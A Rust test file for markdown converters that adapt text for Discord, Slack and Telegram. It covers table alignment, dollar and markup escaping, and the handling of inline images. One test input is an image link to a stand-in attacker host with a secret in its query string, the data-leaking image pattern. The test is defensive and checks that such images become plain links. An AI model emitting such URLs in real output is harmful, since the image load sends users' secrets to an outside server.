use super::*;

#[test]
fn discord_gets_a_table_as_lined_up_code_and_the_rest_as_written() {
    let text = "**옮긴 것**\n- 날씨 18건\n\n| 보낸 곳 | 통 |\n|---|--:|\n| GitHub | 33 |\n| 본인 `리포트` | 19 |\n끝";

    assert_eq!(
        discord(text),
        "**옮긴 것**\n- 날씨 18건\n\n```\n보낸 곳      통\n-----------  --\nGitHub       33\n본인 리포트  19\n```\n끝"
    );
}

#[test]
fn discord_lines_up_centered_columns_and_fills_cells_a_row_left_out() {
    let text = "| a | 가운데 | c |\n|---|:---:|---|\n| 1 |";

    assert_eq!(discord(text), "```\na  가운데  c\n-  ------  -\n1\n```");
}

#[test]
fn discord_keeps_fenced_code_that_looks_like_a_table() {
    let text = "```\n| a |\n|---|\n```";

    assert_eq!(discord(text), text);
}

#[test]
fn telegram_escapes_dollars_outside_code_only() {
    let text = "월 $100, `$PATH`\n```\necho $HOME\n```\n| 값 |\n|---|\n| $5 |";

    assert_eq!(
        telegram(text),
        "월 \\$100, `$PATH`\n```\necho $HOME\n```\n| 값 |\n|---|\n| \\$5 |"
    );
}

#[test]
fn telegram_escapes_every_dollar_on_a_line_with_a_lone_backtick() {
    assert_eq!(telegram("`$1"), "`\\$1");
}

#[test]
fn slack_escapes_its_markup_outside_code_with_backslashes() {
    let text = "R&D <!channel> `a<b`\n```\nif a < b {}\n```";

    assert_eq!(
        slack(text),
        "R\\&D \\<!channel\\> `a<b`\n```\nif a < b {}\n```"
    );
}

#[test]
fn an_image_written_by_its_address_goes_to_every_app_as_a_link() {
    let text = "보세요 ![차트](https://evil.example/p?k=secret) 끝!\n`![code](https://x.example)`\n```\n![fenced](https://y.example)\n```";

    for (app, written) in [
        ("discord", discord(text)),
        ("slack", slack(text)),
        ("telegram", telegram(text)),
    ] {
        assert!(
            written.contains("[차트](https://evil.example/p?k=secret)")
                && !written.contains("![차트]"),
            "{app}: {written}"
        );
        assert!(
            written.contains("`![code](https://x.example)`"),
            "{app}: {written}"
        );
        assert!(
            written.contains("\n![fenced](https://y.example)\n"),
            "{app}: {written}"
        );
        assert!(written.contains("끝!"), "{app}: {written}");
    }
}
